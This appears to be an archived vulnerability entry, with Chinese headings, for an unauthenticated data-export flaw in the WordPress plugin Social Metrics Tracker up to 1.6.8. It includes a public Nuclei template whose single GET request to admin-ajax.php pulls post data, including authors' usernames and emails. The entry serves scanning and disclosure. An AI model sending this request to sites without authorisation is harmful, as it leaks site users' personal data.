---
title: 'wordpress-social-metrics-tracker: Social Metrics Tracker <= 1.6.8 - Unauthorised Data Export'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: wordpress-social-metrics-tracker
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-social-metrics-tracker.yaml
biupoc_url: https://poc.biu.life/ti/5XVgApgeRbInct3ImXhKln0XUlKLpnSlF7rK1M_qzttpeDOwwALbVb7rW8JHOONYZI2FDCRKieVklU66rin7BfMuYCM9cLc6d3VGeR1dSVT8IVwNmFwfV0fBc0uW_B6SGLKS_Kh4Jyo
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/wordpress_social_metrics_tracker/
- https://wpscan.com/vulnerability/f4eed3ba-2746-426f-b030-a8c432defeb2/
- https://s4e.io/tools/social-metrics-tracker-information-disclosure
- https://wpscan.com/plugin/social-metrics-tracker/
- https://github.com/bcole808/wp-social-metrics-tracker
---

# wordpress-social-metrics-tracker: Social Metrics Tracker <= 1.6.8 - Unauthorised Data Export

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5XVgApgeRbInct3ImXhKln0XUlKLpnSlF7rK1M_qzttpeDOwwALbVb7rW8JHOONYZI2FDCRKieVklU66rin7BfMuYCM9cLc6d3VGeR1dSVT8IVwNmFwfV0fBc0uW_B6SGLKS_Kh4Jyo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：wordpress-social-metrics-tracker
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The lack of proper authorisation when exporting data from the plugin could allow unauthenticated users to get information about the posts and page of the blog, including their author's username and email.

## PoC

```yaml
id: wordpress-social-metrics-tracker

info:
  name: Social Metrics Tracker <= 1.6.8 - Unauthorised Data Export
  author: randomrobbie
  severity: medium
  description: |
    The lack of proper authorisation when exporting data from the plugin could allow unauthenticated users to get information about the posts and page of the blog, including their author's username and email.
  reference:
    - https://wpscan.com/vulnerability/f4eed3ba-2746-426f-b030-a8c432defeb2
  metadata:
    max-request: 1
  tags: wordpress,wp-plugin,wp,unauth,wpscan,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-admin/admin-ajax.php?page=social-metrics-tracker-export&smt_download_export_file=1"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Main URL to Post"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502210081a4772278e4967a96d900776ed4de6a5ad21e74232ca8848cc90c4d998bace902205615299aee0abb7269972726981c8a90f52f01411568d95992aab7815c6cad0f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-social-metrics-tracker-social-metrics-tracker-1-6-8-unauthorised-data-export.yaml`](../../pocs/2025/2025_wordpress-social-metrics-tracker-social-metrics-tracker-1-6-8-unauthorised-data-export.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-social-metrics-tracker.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/wordpress_social_metrics_tracker/
- https://wpscan.com/vulnerability/f4eed3ba-2746-426f-b030-a8c432defeb2/
- https://s4e.io/tools/social-metrics-tracker-information-disclosure
- https://wpscan.com/plugin/social-metrics-tracker/
- https://github.com/bcole808/wp-social-metrics-tracker
